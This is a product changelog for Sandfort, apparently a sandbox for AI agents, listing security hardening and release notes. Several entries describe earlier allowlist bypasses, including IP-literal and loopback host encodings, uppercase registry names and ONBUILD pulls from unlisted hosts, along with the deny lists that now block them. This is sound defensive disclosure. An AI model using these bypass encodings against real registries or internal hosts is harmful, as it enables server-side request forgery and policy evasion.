# Changelog

Note: commit hashes in this file refer to the private pre-publication history and are kept as internal references; they do not resolve in the public repository. Some entries also reference internal paths (`.context/`, `context/`, `marketing/`, `media/`) that are not part of the public tree; the guides for public use are `docs/connect-guide.md` and `docs/beta-quickstart.md`.

All notable changes to the Sandfort product are recorded in this file.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/). The project intends to
use [Semantic Versioning](https://semver.org/spec/v2.0.0.html), but there are no published
releases yet.

This file is the source of truth for what the product actually does. Each entry is derived from the commit
history (`git log`) and verified in the code. The hash in parentheses is the commit that introduced the change. Dates are
commit dates; they are not release dates.

## [Unreleased]

The version in `pyproject.toml` and in the OpenAPI spec is `0.1.0`. Every build deployed to the hosted
beta carries the git tag `v0.1.0-beta.<runda>` on the exact commit. No document, including this
header, names the current tag: a file inside a tagged commit cannot name its own tag
and would always lag one deployment behind. The current build is read from `build_sha` in `GET /v1/status` and
compared with the commit of the newest tag `v0.1.0-beta.<runda>` (an annotated tag is resolved to its commit with
`^{commit}`); the release note `RELEASE.txt` in the delivery names the same tag and commit
(`docs/beta-terms.md`, section 5). An official `0.1.0` release does not exist and the release date is not
determined. Numbers (tests, commits, HTTP operations) are not kept in this header because they go stale quickly:
the test count is in `README.md` (Status section), and the HTTP operation count is computed from the exported spec
`openapi/sandfort.v1.json`.

Round headings in the "Fixes outside phases" section are worded relative to the previous tag ("after tag
`v0.1.0-beta.N-1`") and stay that way permanently, without later renaming once the round tag is delivered:
the heading is accurate both before and after deployment, so it never contradicts the deployment.

Convention for the hash of documentation entries: the "Documentation" entry of the newest round carries the description "(this
commit; the hash is recorded in the next round)", because a commit cannot name its own hash. The next
round replaces that description with the real hash from `git log`.

### Documentation and site (2026-11-10)

#### Changed
- **Landing and docs site**: `site/index.html` is the only version of the landing page; the numbers on it follow the spec and tests.
- **docs.sandfort.dev**: generated from `docs/beta-terms.md`, `docs/operations.md` and `marketing/pilot/beta-connect-guide.md` (`scripts/build_docs_site.py`, output in `site/docs/`), with the landing page style; `openapi.json` is a copy of the spec.
- **`/docs` and `/redoc` on the API**: dark theme aligned with the landing page (`src/sandfort/api/docs_theme.py`); CSP and SRI unchanged.
- Removed the comparison with competitors from the landing page; dead domains `*.lokalasistent.com` replaced with `sandfort.dev`.

#### Added
- **Landing, Governance**: animated display of the audit chain instead of a static terminal, CSS only (4261656). Five chained rows; `evt_1042` was rewritten from `request.denied` to `sandbox.start`, and `audit-verify` reports `hash_mismatch: recomputed hash differs` on that row and exits with 3. The text matches `admin_cli audit-verify` and `ChainFinding.render()`. With `prefers-reduced-motion`, the final state is shown.

#### Fixed
- **Landing script blocked by CSP**: The CSP of the `sandfort.dev` site (`landing.conf` in the `sandfort-static-nginx` ConfigMap) had no `script-src`, so the browser blocked the inline script: the tabs in the "Agent loop" section and the Hosted beta / Self-hosted switch did not respond, and the hero REPL did not animate. The script was moved to `site/landing.js`, `deploy/redeploy-beta.sh landing` now ships it too, and the landing CSP gets `script-src 'self'` (without `'unsafe-inline'`, same as docs). Commit ced4b7d.

### Fixes outside phases

#### Release preparation for v0.1.0-beta.100 (after tag v0.1.0-beta.99)
- Release scope. `v0.1.0-beta.100` carries round 128 (B286, B283, B278, B274, B245, B246, B248) and round 129 (B157, B247, B13, B287, G29) on top of the tree of `v0.1.0-beta.99`. The hosted beta never ran `0.1.0b99`: it runs `0.1.0b98` and goes straight to `0.1.0b100`, so the items of `v0.1.0-beta.99` reach it with this release. It is a server release with no migration and no client package: a diff of `src/sandfort/migrations`, `sdk`, `cli`, `mcp_server` and `openapi` between the tree of `v0.1.0-beta.99` and this one is empty, so `alembic_version` stays `0032`, the count is still 95 operations on 73 paths, and `sandfort-sdk` 0.1.0b97, `sandfort-mcp` 0.1.2 and `@sandfort/sdk` 0.2.6 stay the newest published. Nothing in rounds 128 and 129 is BREAKING. The only change a client can see is B286, the `WWW-Authenticate` header on a 401 from `/v1`. The start warning of B283 is for operators who self-host, and B157 changes `/console`, which stays closed on the hosted beta.
- Operator runbook updated for `v0.1.0-beta.100`: the egress TLS secret is added to the beta environment before the `api` step (the phase 1h live check follows the release), every step of `v0.1.0-beta.99` that never ran is carried over, and the order of the Ingress deletion, `docs`, `landing`, the VM reboot, the host step for the dockerd guard and its checks is written out with the rollbacks.
- Site (`site/index.html`, `tests/test_docs_release_b100.py`, text only, not breaking). The ledger says `95 HTTP operations in 0.1.0b100`. The count is unchanged, only the release it names moves. The collected test count is re-pinned in `README.md` and `site/index.html` on the final commit.
- Docs (`README.md`, `docs/registry-pull-limits-design.md`, text only). The collected test count in `README.md` names the tree released as `v0.1.0-beta.100`. The design record of the failed pull limits says the work shipped in `v0.1.0-beta.99` and that the hosted beta runs it from `0.1.0b100`.
- Docs (draft notice only, nothing sent, `marketing/pilot/notice-2026-12-beta-terms-amendment.md`, `tests/test_notice_beta_terms_amendment_w1l12.py`). The client notice gets a seventh part for `0.1.0b100` with the B286 header (what to do is nothing) and the self-hosted start warning of B283, and its sixth part says the items of `0.1.0b99` apply from the upgrade to `0.1.0b100`. It is sent once `GET /v1/status` shows `0.1.0b100`, and a version that stops at part 5 or part 6 is not sent.

- Docs (`docs/registry-pull-limits-design.md`, `examples/gate12.py`, text only, found by the public diff review of this release). The design record said B278 steps 1 to 4 shipped in `v0.1.0-beta.99`. It now says steps 2 to 4, as this changelog and its own section 8 do. It also said register is the one route that pulls inline. It now says that an inline create (jobs off) also pulls inside the request, through a code path the limiter does not see. The gate 12 docstring says that on a Linux host with `deploy/host-setup.sh` applied the host guard admits only the configured proxy port, so `GATE12_PROXY_PORT` must name it and the deployed proxy must be stopped for the run, as gate 11 already says.

#### Round 129 (after tag v0.1.0-beta.99)
- Security (`src/sandfort/api/console_assets.py`, `src/sandfort/api/console_audit.py`, `src/sandfort/api/routes/console.py`, `tests/test_console_error_text_b157.py`, `tests/test_console_hardening_b149.py`, B157 F9 and F7, not breaking). The `/console` policy has 8 directives and ends with `require-trusted-types-for 'script'`. The page no longer puts browser error text into the DOM. A failed request shows `request failed (network error)`, an answer that is not JSON shows `response was not valid JSON`, and any other failure, such as valid JSON of a shape the page does not read, shows `unexpected response`. An HTTP failure keeps `<path> -> HTTP <status>`. The harness has no Trusted Types engine, so the directive is pinned as a header and by source checks only, and a check in a real browser is still open, as are F6 and the report address of F7, which needs a new route. `/console` stays closed on the hosted beta.
- Tooling (`marketing/video/audit-demo/data-pack.md`, `marketing/video/audit-demo/recording-runbook.md`, `media/video/pitch/sandfort-beta-day/tools/build-film-data.py`, `media/video/pitch/sandfort-beta-day/tools/check-film-data.py`, `scripts/export_public.sh`, `tests/test_film_tools_digest_b247.py`, B247, film tooling, not shipped). The film tools read the digest of an audit row from `hmac_sha256` first and from `sha256` second, and skip an entry that has only a length (an unkeyed chain). The privacy scan finds a digest entry at any key or depth. The data pack and the recording runbook describe the three row shapes.
- Example (`examples/gate12.py`, `examples/gate12_support.py`, B13 phase 1h rehearsal, no product change). A local gate for TLS termination in the egress proxy. It runs the proxy and a role-all server with `SANDFORT_EGRESS_TLS_SECRET` set on a local Docker daemon and checks the sandbox CA install, curl trust without `-k`, an allowed GET through the bridge, the `http_method` and `http_path` refusals and a host off the allowlist. It needs outbound internet. It passed twice on 2026-12-15 on Docker 29.8.2 (macOS arm64, `container` tier, example.com) and found no product bug. The proxy of the hosted beta still has no TLS secret, so the live check of phase 1h is open.
- Tests (`tests/docker_volume_scope_support.py`, `tests/test_docker_volume_scope_b287.py`, `tests/test_docker_volume_transfer_r67.py`, B287, test only, not breaking). The leak check of the r67 volume tests lists only the helper containers that mount the volume of the test itself, so a helper left by another run on the same Docker daemon no longer fails an unrelated test. A real leak of the test's own volume is still found. The teardown of the volume fixture removes helpers of its volume first.
- Site (`site/compare.html`, `site/sitemap.xml`, `tests/test_compare_page.py`, G29, text only, not breaking). The sources of the compare page were read again on 2026-12-15. OpenSandbox is now `release-1.3.1`, the multi-tenancy wording follows its current guide (three tenant key providers, tenants on Kubernetes only) and the E2B BYOC FAQ wording follows the current text. Every check date on the page is pinned to one constant by the test. The page is live only after the owner's landing redeploy.
- Documentation (`docs/operations.md` for B157 and the phase 1h paragraph, the rebuilt `site/docs/operations.html`, this commit, the hash is recorded in the next round).

#### Round 128 (after tag v0.1.0-beta.99)
- Fix (`src/sandfort/errors.py`, `src/sandfort/api/errors.py`, `src/sandfort/auth/authenticate.py`, `tests/test_www_authenticate_b286.py`, B286, found by an automated pentest, not breaking). A 401 from the `/v1` auth layer carries `WWW-Authenticate: Bearer` (RFC 6750 section 3). When a key or session token was sent and refused (bad prefix, unknown key, wrong secret, revoked or expired key, and every session token refusal, including another org, a stale role and a disabled user), the header is `Bearer error="invalid_token"`. A missing header or a header with another scheme or an empty token gets plain `Bearer`. Status, code, message and body are unchanged, and so are the audit rows of revoked and expired keys. The SSO exchange, the SCIM routes and `/metrics` send no challenge, and SCIM keeps its `application/scim+json` body. `openapi/sandfort.v1.json` is unchanged.
- Operations (new `src/sandfort/stored_image_refs_check.py`, `src/sandfort/main.py`, `pyproject.toml`, `tests/test_stored_ref_start_warning_b283.py`, B283, not breaking). `sandfort-server` with role `all` or `api` reads the ready snapshot rows once at start and logs one warning with the number of rows whose stored image a create by snapshot id or name refuses with 422 under the current `SANDFORT_ALLOWED_REGISTRIES` (IP-literal and loopback registries count under `*` or an empty list, local `sandfort-snapshot:` images are exempt), and how to fix them. The count is of snapshot rows, not of distinct images. The line names no org, snapshot id or image, the check never refuses the start, a SQLite file that does not exist is not created, and a database that cannot be read gives no line from this check (`schema_check` already warns). It is not part of the `create_app` factory. `sandfort.stored_image_refs_check` joins the forbidden modules of the domain import contract.
- Docs (`docs/registry-pull-limits-design.md`, new, `.context/decisions.md`, B278 step 6, design only, no code). Options for limiting failed image pulls of async sandbox creates and image builds, which the per-key register limit of round 127 does not count. The recommended option counts failures per org in a 600 s window, on the immutable `created_at` of the sandbox row and on `occurred_at` of the audit rows for builds, treats only a create that names a registry reference (not a `snap_` id or an existing snapshot name) as a pull, and names migration 0033 with two indexes. Nothing is built until the owner picks an option.
- Docs (`docs/isolation-tiers.md`, `tests/test_isolation_tiers_patching_b274.py`, B274 step 3). The microvm section says that keeping the kernels and runtimes current is the operator's job: the host kernel that every `container` sandbox shares and that runs `runsc`, the kernel that runs KVM for Kata (inside a VM, as on the hosted beta, that is the kernel of that VM, and the outer host kernel belongs to whoever runs that host), and the Kata and gVisor releases. The test also refuses a sentence that calls `microvm` stronger, safer or better isolated.
- Docs (`marketing/pilot/notice-2026-12-beta-terms-amendment.md`, `marketing/content/audit-chain-article.md`, `marketing/content/siren-sandbox-escape.md`, `marketing/video/audit-demo/protections.md`, `context/plan-2026-12.md`, `tests/test_marketing_digest_copy_b246.py`, `tests/test_notice_beta_terms_amendment_w1l12.py`, `scripts/export_public.sh`, B245, B246, B248, text only). The draft notice, the two audit article sources, the film's protections page and the plan say that `command`, `code`, `args`, `cmd` and `token` keep an HMAC-SHA256 digest from `0.1.0b98` and `stdin` from `0.1.0b97`, that rows written earlier keep the unsalted digest, and that a principal with `toolbox` and `audit:read` in the same organisation can still confirm a guess with one call per guess. The new test refuses an unsalted-digest sentence about those keys that does not scope itself to before `0.1.0b98`. It reads `marketing/`, so it is in the export `EXCLUDES`.
- Documentation (`docs/connect-guide.md` and the pilot guide copy for B286, `docs/operations.md` and `docs/security.md` for B283, the rebuilt `site/docs/` pages `guide.html`, `isolation-tiers.html`, `operations.html` and `security.html`, `3a1bcaf8`).

#### Release preparation for v0.1.0-beta.99 (after tag v0.1.0-beta.98)
- Release scope. `v0.1.0-beta.99` carries round 126 (B279, B280) and round 127 (B268, B269, B273, B278 steps 2, 3, 4 and the first half of 6, B283) to a tag for the first time. It is a server release with no migration and no client package: `git diff --stat ef9764f8..55f7ab06 -- src/sandfort/migrations sdk cli mcp_server` is empty, so `alembic_version` stays `0032` and `sandfort-sdk` 0.1.0b97, `sandfort-mcp` 0.1.2 and `@sandfort/sdk` 0.2.6 stay the newest published. `openapi/sandfort.v1.json` changes by one description line (the `snapshot` field of the sandbox create body), so the count is still 95 operations on 73 paths. The BREAKING items are B279 (a first path component with an uppercase letter names a registry), B280 (a build base image with ONBUILD triggers is refused), B278 step 2 (a `prod` start refuses an empty `SANDFORT_ALLOWED_REGISTRIES`), B278 step 4 (IP-literal and loopback registries are refused with an empty list or `*`) and B283 (a stored snapshot image outside the list is refused at create). B268, B269, B273 and B278 steps 3 and 6 add limits, headers, wording and a host rule, and break no answer that worked before. The dockerd OUTPUT guard of B278 step 3 only takes effect on a host after `host-setup.sh` has run again.
- Operator runbook updated for `v0.1.0-beta.99`: no migration, and the registry list is read before the `api` step because a `prod` start now refuses an empty one.
- Site (`site/index.html`, `tests/test_docs_release_b99.py`, text only, not breaking). The ledger says `95 HTTP operations in 0.1.0b99`. The count is unchanged, only the release it names moves. The collected test count is not touched here.
- Site (`site/ai-agent-sandbox-latency-benchmark.html`, `site/sitemap.xml`, `site/llms.txt`, the footer links of the article pages, `deploy/redeploy-beta.sh`, `tests/test_site_article_registry.py`, new in this release, text and deploy list only, not breaking). The latency benchmark article (written 2026-12-01, `marketing/content/ai-agent-sandbox-latency-benchmark.md`) is in the tree, in the sitemap with `lastmod` 2026-12-15, in `llms.txt` and in the `landing` ConfigMap list (16 live files instead of 15). The page, its sitemap date and its footer links are dated 2026-12-15, so a `landing` run before that day publishes it early.
- Docs (draft notice only, nothing sent, `marketing/pilot/notice-2026-12-beta-terms-amendment.md`, `tests/test_notice_beta_terms_amendment_w1l12.py`). The client notice gets a sixth part for `0.1.0b99`: the registry checks (B279, B283, B280) as BREAKING, the `/readyz` limit, the failed register limit, the new headers, a short bullet for a self-hosted server (B278 steps 2 and 3, B273) and no client package changed. It is sent once `GET /v1/status` shows `0.1.0b99`.
- Docs sweep (`docs/*.md`, `site/docs/`, `README.md`, text only). No page names round 126 or 127 as unreleased, so `docs/*.md` and the rebuilt `site/docs/` pages are unchanged. The collected test count in `README.md` and `site/index.html` is re-pinned by the integrator on the final commit.

#### Round 127 (after tag v0.1.0-beta.98)
- Security (`src/sandfort/services/image_policy.py`, `src/sandfort/config_runtime.py`, `tests/test_image_policy_host_literals_b278.py`, B278 step 4, BREAKING for registries named by an IP address or a loopback name). With an empty `SANDFORT_ALLOWED_REGISTRIES` or the single entry `*`, a registry named by an IP literal (dotted, short, integer and hex IPv4 such as `10.0.0.5`, `127.1`, `2130706433`, `0x7f.1`, and bracketed IPv6 such as `[::1]`) or a loopback name (`localhost`, `*.localhost`, `ip6-localhost`, `ip6-loopback`, `localhost.localdomain`, `localhost4`, `localhost6`, `localhost4.localdomain4`, `localhost6.localdomain6`) gets the same 422 as an unlisted registry, in sandbox create (`snapshot`), snapshot register (`image`) and image builds (`base_image`). Listing the host by name allows it. `*` must be the only entry. A DNS name that resolves to a private address is not refused by the API, no lookup is made (`docs/security.md` "Registry pulls").
- Security (`src/sandfort/services/sandbox_snapshot_resolution.py`, `src/sandfort/api/schemas/snapshot_field.py`, `tests/test_snapshot_stored_ref_policy_b283.py`, B283, BREAKING for snapshots whose stored image is now outside the list). A create by snapshot id or name checks the image the snapshot row stores against the current registry list, with the same rules and the same 422. Local `sandfort-snapshot:` images from commits and builds are exempt. The `snapshot` field description in `openapi/sandfort.v1.json` says so (one line, no new operation).
- Security (`src/sandfort/preflight.py`, `src/sandfort/admin_doctor_rows.py`, `deploy/k8s/configmap.yaml`, `deploy/selfhost/sandfort.env.example`, `tests/test_preflight_registries_b278.py`, B278 step 2, BREAKING for `prod` servers with an empty list). A `prod` start refuses an empty `SANDFORT_ALLOWED_REGISTRIES` with one preflight line, reported together with the other blockers. `*` accepts any registry on purpose. `doctor` has four states for `allowed registries`: a listed set is PASS, `*` is WARN, an empty list is FAIL in `prod` and WARN elsewhere. Both kits now set `docker.io,ghcr.io,quay.io`.
- Fix (`src/sandfort/preflight.py`, `src/sandfort/config_auth.py`, `tests/test_unkeyed_digest_fields_b273.py`, B273). The refused prod start and the start warning for an unkeyed audit chain now name all six fields whose audit row keeps only the byte length: `stdin`, `command`, `code`, `args`, `cmd` and `token`.
- Security (`src/sandfort/api/routes/health.py`, `src/sandfort/api/peer_limit.py`, `tests/test_health_head_readyz_limit_b268.py`, B268). `/readyz` is limited per connection peer address: a burst of 20, then 1 per second, then 429 `RATE_LIMITED` with `Retry-After`, before the database or the driver is touched. `SANDFORT_RATE_LIMIT_ENABLED=false` turns it off. `/healthz` and `/v1/status` are not limited. `HEAD /healthz` and `HEAD /readyz` answer with the status and headers of `GET` and no body (out of the spec, like `HEAD /v1/status`). Behind a proxy that is not trusted for forwarded headers, all callers share the proxy's bucket.
- Security (`src/sandfort/api/security_headers.py`, `tests/test_security_headers_b269.py`, B269). Every answer carries `Cross-Origin-Opener-Policy: same-origin` and a `Permissions-Policy` that turns off camera, microphone, geolocation, payment, USB and other device features, and JSON and empty answers carry `Cross-Origin-Resource-Policy: same-origin`. `Cross-Origin-Embedder-Policy` is not sent, because `/docs` and `/redoc` load their bundles from `cdn.jsdelivr.net`.
- Security (new `deploy/dockerd-egress-guard.sh`, `deploy/host-setup.sh`, `deploy/release-bundle.sh`, `deploy/selfhost/INSTALL.md`, `tests/test_host_setup_dockerd_guard_b278.py`, B278 step 3). `host-setup.sh` adds the chain `SANDFORT-DOCKERD-OUT` on `OUTPUT` (IPv4 and IPv6) for the Docker and containerd service cgroups, so the daemon cannot open TCP connections to loopback, private, link-local, carrier-grade NAT or the host's own addresses while it pulls. TCP port 53, the Sandfort bridges, `br-+` and the CIDRs in `SF_DOCKERD_GUARD_ALLOW` are exempt, and `SF_DOCKERD_GUARD=0` turns it off and removes jumps an earlier run left. It needs cgroup v2 and the iptables cgroup match, holds only on hosts where the script ran, and must run again after a reboot or a restart of Docker or containerd. Integrator commit `8498a3dc` taught three older host-setup test files the new chain.
- Security (new `src/sandfort/api/register_pull_limit.py`, `src/sandfort/api/routes/snapshots.py`, `tests/test_register_pull_limit_b278.py`, B278 step 6, first half). One key with 10 failed image pulls on `POST /v1/snapshots` within 600 s gets 429 `RATE_LIMITED` with `Retry-After` until the oldest failure is 600 s old. Pulls still running count toward the limit, so concurrent registers cannot pass it. Counts live in the memory of each api process. `SANDFORT_RATE_LIMIT_ENABLED=false` turns it off. Pulls of async sandbox create and image build jobs are not counted, and the error classes of refused pulls are unchanged (owner decision open).
- Documentation (`docs/security.md` "Registry pulls", `docs/operations.md`, `docs/connect-guide.md` and the pilot guide copy, `deploy/k8s/README.md`, `site/docs/`, `55f7ab06`).

#### Round 126 (after tag v0.1.0-beta.98)
- Security (`src/sandfort/services/image_policy.py`, `tests/test_image_policy_uppercase_b279.py`, B279, BREAKING only for references dockerd already read as a registry). `image_registry()` now follows dockerd's `splitDockerDomain` rule: the first path component names a registry when it contains `.` or `:`, equals `localhost`, or has an uppercase letter. Before, `Ip6-localhost/x`, `Ubuntu/x` or `Kubernetes/x` were filed under `docker.io`, so they passed `SANDFORT_ALLOWED_REGISTRIES` while dockerd dialled that host on 443 or 80. With an allowlist set, these references now get 422 `images from the registry 'ip6-localhost' are not allowed` in sandbox create (`snapshot`), snapshot register (`image`) and image builds (`base_image`). Without an allowlist nothing changes. Snapshot names with an uppercase first component still resolve, because name resolution runs before the check. Found by a bypass review of the B278 allowlist (74f99a2d).
- Security (`src/sandfort/drivers/docker/build.py`, new `src/sandfort/drivers/docker/build_base_guard.py`, `tests/test_build_onbuild_guard_b280.py`, `tests/test_docker_build_onbuild_b280.py`, `tests/test_image_build_errors_r35.py`, B280, BREAKING for builds from a base image with ONBUILD triggers). Before an image build opens, the driver inspects the base image, pulls it only when it is missing (the same freshness as before: the build call never pulled a present base), and refuses the build with `image build failed: the base image declares ONBUILD triggers, which builds do not run` when `Config.OnBuild` is not empty. The build then runs `FROM` the checked image ID with `pull=False`, so a retag of the same name between the check and the build does not change what is built. Before, a base image on an allowed registry could carry `ONBUILD COPY --from=<host:port>/x`, and the classic builder pulled that image from any host, which got around `SANDFORT_ALLOWED_REGISTRIES`. Limits: the build log shows `FROM sha256:<id>` instead of the name, failure messages still name the reference. A client without `inspect_image` fails the build instead of skipping the check (85450c2c, 3d7e7d0c, the fail-closed change in the integration commit).

#### Release preparation for v0.1.0-beta.98 (after tag v0.1.0-beta.97)
- Release scope. `v0.1.0-beta.98` carries rounds 120 to 124 to a tag for the first time. It is a server release: no SDK, CLI, MCP or OpenAPI source changed since `v0.1.0-beta.97` (`sandfort-sdk` 0.1.0b97 stays the newest client on PyPI, `@sandfort/sdk` 0.3.0 and `sandfort-mcp` 0.1.3 are still unpublished, the only client-side line is the B263 note in `sdk/typescript/README.md`). The one schema change is migration `0032` (round 120, three new egress summary tables, no column added to an existing table).
- Docs (`docs/operations.md`, `docs/governance.md`, `docs/security.md`, `docs/egress-v2-design.md`, rebuilt `site/docs/operations.html`, `governance.html` and `security.html`, `tests/test_docs_release_b98.py`, text only, not breaking). The three egress traffic summary paragraphs no longer say the feature is outside every tagged release: it is in `0.1.0b98` and stays off until an operator sets it up (the report route is mounted only with `SANDFORT_EGRESS_REPORT_ROUTE_ENABLED` and the egress secret, `SANDFORT_EGRESS_REPORT_S` defaults to `0`, and it has not been turned on and checked on a live deployment). The B5 design record `docs/egress-v2-design.md` said the same in three places (the update note, the status line of section 16 and of 16.11), found by the review of the public diff, and now names release `0.1.0b98` too. `docs/operations.md` gets a revision `0032` note next to the `0031` one: an image of `0.1.0b97` or older on a database at `0032` stops in alembic with `Can't locate revision identified by '0032'` and loops, so `redeploy-beta.sh rollback` alone cannot return, and the way back is `alembic downgrade 0031` in the still running new container followed at once by `rollback`, or the pre-release dump. The downgrade drops the three tables and the counts not yet written, written `sandbox.egress_summary` rows stay and the chain stays valid.
- Site (`site/anthropic-siren-agent-sandbox.html`, `site/audit-chain-verification-ai-agent-sandbox.html`, `tests/test_site_audit_digest_copy_b200.py`, text only, not breaking). The two articles said command, code and args keep an unsalted SHA-256 digest. Since round 122 (B199) `command`, `code`, `args`, `cmd` and `token` keep `hmac_sha256` and `length` with `SANDFORT_AUDIT_CHAIN_KEY` set, or `length` alone without it, and rows written before `0.1.0b98` keep `sha256`. The articles now say so.
- Docs (draft notice only, nothing sent, `marketing/pilot/notice-2026-12-beta-terms-amendment.md`, `tests/test_notice_beta_terms_amendment_w1l12.py`). The client notice gets the `0.1.0b98` changes: the B199 audit digest shape (BREAKING for a reader of audit details), no client package changed, planned api restarts announced in `data.notice` of `GET /v1/status`, egress summaries shipped off. It is sent once `GET /v1/status` shows `0.1.0b98`.
- Site (`site/compare.html`, `site/sitemap.xml`, `tests/test_compare_page.py`, text only, not breaking, G26). From the market watch PR of 2026-12-08, re-read against primary sources on 2026-12-11: the OpenSandbox ROADMAP no longer has an "Agent in-sandbox audit trail" row (it has "Developer console and lifecycle history", Implementing, which links OSEP-0029, and OSEP-0029 still says no tamper evidence), OpenShell's latest release is `v0.1.12` (2026-12-08), the OpenShell OCSF source points at the moved `ocsf-events.mdx` page, and mirror sources are replaced with `api.github.com` and raw GitHub files.
- Runbook (`.context/deployment.md`). The release section is rewritten for `v0.1.0-beta.98`: dump first, migration `0031` to `0032` confirmed by `alembic_version` and the redeploy line `database upgraded to head` (the image prints no `Running upgrade` line), the B225 start check refuses a `prod` start on a database behind head so a compose `command:` that skips alembic must go, the public CI docker job must be green on the tag before the api step, the first live run of the B230 notice step, the `0032` rollback, and the checks after api, docs and landing.

#### Round 124 (after tag v0.1.0-beta.97)
- Server start (`src/sandfort/schema_check.py`, `src/sandfort/main.py`, `docs/operations.md`, `tests/test_schema_check_b225_b252.py`, `tests/test_preflight_r59.py`, `pyproject.toml`, BREAKING for a prod start on a database that is not at the migration head, B225). `sandfort-server` (and `python -m sandfort.main`) now compares the database revision with the head of the migration scripts in the package once, before it builds the application, for the roles `all`, `api` and `worker`. With `SANDFORT_ENVIRONMENT=prod` a database that is behind the head, at a revision the server does not know, or without an `alembic_version` table stops the start with one `error:` line and exit code 2. The line names the stored and the expected revision (only the expected one when there is no `alembic_version` table) and the fix: `alembic upgrade head` or `python -m sandfort.admin_cli migrate` for a database that is behind, the matching image or a restore for an unknown revision. Outside `prod` the same findings are warnings and the start goes on. A database that cannot be reached within 3 s gives one warning and no finding, and a missing SQLite file is reported, not created. The `create_app` factory behind `uvicorn --factory` does not run the check. The images already migrate before they start (`deploy/Dockerfile` runs `alembic upgrade head` before `sandfort-server`, `deploy/selfhost/Dockerfile` runs `admin_cli migrate`), and the Kubernetes upgrade steps run the migrate Job before the rollout, so a pod that starts first exits 2 until the Job is done. `sandfort.schema_check` is in the domain layer's forbidden modules.
- Server start (same files, not breaking, B252). When the egress summary closer runs (every process with workers) or the report route is on with the egress secret set, the start check also looks for the `loss_intervals` column of `egress_reporters`. Migration 0032 was edited in place in round 122 (B210), so a development database migrated by the earlier 0032 is at the head without that column. The finding names the reset: `alembic downgrade 0031`, then `alembic upgrade head`.
- Egress summaries (`src/sandfort/domain/loss_intervals.py`, `src/sandfort/db/repositories/egress_reporters.py`, `src/sandfort/domain/egress_summary_rules.py`, `src/sandfort/workers/egress_summary.py`, `docs/governance.md`, `tests/test_egress_loss_intervals_malformed_b251.py`, `tests/test_egress_loss_intervals_b5.py`, not breaking, B251). A stored `loss_intervals` value that does not parse (text that is not JSON on SQLite, a JSON value that is not a list of at most 8 ordered pairs of datetimes) raised `InternalError` from every read and write of the reporter row, so the closer pass failed. It is now read as one loss interval over all time: every window that names the reporter closes with `complete` false, `carried_from` does not move, other reporters and buckets close as before, and the closer logs one error per pass naming the reporter, never the stored text. `store_loss` adds the counts and leaves the stored value as it is, so the coverage never shrinks, and `clear_losses` skips the row. The row stays until it is fixed by hand or pruned 7 days after its last report. The column is read as text and parsed in Python on SQLite and Postgres.
- Config (`src/sandfort/config_auth.py`, `src/sandfort/config.py`, `tests/test_unkeyed_start_warning_b267.py`, not breaking, B267). The `prod` start warning for an unset `SANDFORT_AUDIT_CHAIN_KEY` now also says that an audit row written without the key keeps only the byte length of command, code and args, the same clause as the preflight message of round 123 (B261). The text is the constant `UNKEYED_AUDIT_CHAIN_WARNING`.
- Site (`site/index.html` and nine other `site/*.html` pages, `tests/test_site_r124_b258_b266.py`, text and CSS only, not breaking, B266, B258). The landing page said jobs mode refuses egress allowlists on create. Since round 88 an allowlisted create works in jobs mode and is placed only on nodes whose heartbeat reports the egress stack, so the sentence now says that. Jobs mode still refuses volume mounts on create and has no reset. The section corner marks pushed the page 4 px wider than the viewport with a classic scrollbar, so every page that carries them now sets `main{overflow-x:clip}`, which keeps the sticky navigation working.
- Docs (`site/docs/operations.html`, `site/docs/governance.html`, rebuilt with `scripts/build_docs_site.py`, text only). The rendered docs carry the start check of B225 and B252 and the B251 sentence.

#### Round 123 (after tag v0.1.0-beta.97)
- CI (`.github/workflows/ci.yml`, `scripts/ci_shard.py`, `tests/test_ci_shard_b264.py`, CI only, no change to the server, not breaking, B264). The single job "Lint, types, unit tests" ran the whole non-Docker suite in one pytest step, which took 52.5 min on 2026-12-10, and a 40 minute limit had cancelled run 48516530170 twice at 97 to 98 percent with no failed test. The job is now "Lint and types" (15 min) plus a matrix job "Unit tests (shard N of 3)" with three shards, `fail-fast: false` and 40 min each, and the Docker job needs both. `scripts/ci_shard.py --shards N --index I` prints the test files of one shard. A file weighs its `def test_` count multiplied by the lengths of literal `@pytest.mark.parametrize` lists, files go heaviest first to the lightest shard, and the result depends only on the tree. On the tree of this round the three shards collect 8335, 9477 and 8538 tests. The list goes through a file under `$RUNNER_TEMP` and not through `$(...)` on the pytest line, and the script exits 2 on bad arguments and on an empty shard, so a failure cannot run the whole suite in one shard. The test checks that the shard count in the matrix and on the command line agree. A branch protection rule that requires the old check name has to name the new ones.
- Server (`src/sandfort/api/egress_report_access_log.py`, `src/sandfort/api/optional_routes.py`, `tests/test_egress_policy_access_log_b254.py`, not breaking, B254). A refusal (401, 405, 408, 413 or 503) on `POST /internal/egress/v1/policies` or `/internal/egress/v2/policies`, and the 307 that a path under `/internal/egress/` with a trailing slash draws, wrote one access log line per request. A second filter on the `sandfort.access` logger, `InternalAccessLogSampler`, now lets one such line through a minute with the held back count as `suppressed`, like the report route sampler of round 122 (B227). The 307 is logged under the route `unmatched` without a path, so a pass-through ASGI middleware, `InternalRedirectMarker`, marks a 307 on an internal egress path in a per-request context variable that the filter reads. It is added last so that it wraps `TelemetryMiddleware`. Policy refusals and those 307s share one bucket, so a line that passes can carry a count of the other kind, and the HTTP metrics stay the per-route source. A 200 or 422 of a policy route, any other route and any other 307 are not touched. Both are installed only when the egress secret is set and a policy or report route is mounted. `docs/security.md` says so in place of the sentence that named the policy routes and the 307 as uncovered.
- Egress summaries (`src/sandfort/domain/egress_summary.py`, `tests/test_egress_summary_sequence_b5.py`, `tests/test_egress_merge_loss_removed_b250.py`, not breaking, B250). `merge_loss`, which nothing in `src/`, the SDKs, the CLI or the MCP server called after round 122 replaced the single loss interval with a list (B210), is removed with its five tests. `later` stays, because it is used. A guard test fails if the name comes back.
